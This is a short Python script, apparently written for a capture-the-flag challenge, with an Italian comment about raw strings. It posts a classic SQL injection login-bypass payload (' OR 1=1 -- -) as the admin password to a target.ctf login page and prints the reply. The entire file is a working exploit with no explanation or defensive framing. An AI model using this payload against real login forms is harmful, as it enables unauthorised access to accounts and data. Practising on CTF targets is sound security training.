import requests

url = "http://target.ctf/login"

# Uso r"..." per evitare che Python ci alteri gli apici o i backslash
payload = {
    "username": "admin",
    "password": r"' OR 1=1 -- -"
}

response = requests.post(url, data=payload)
print(response.text)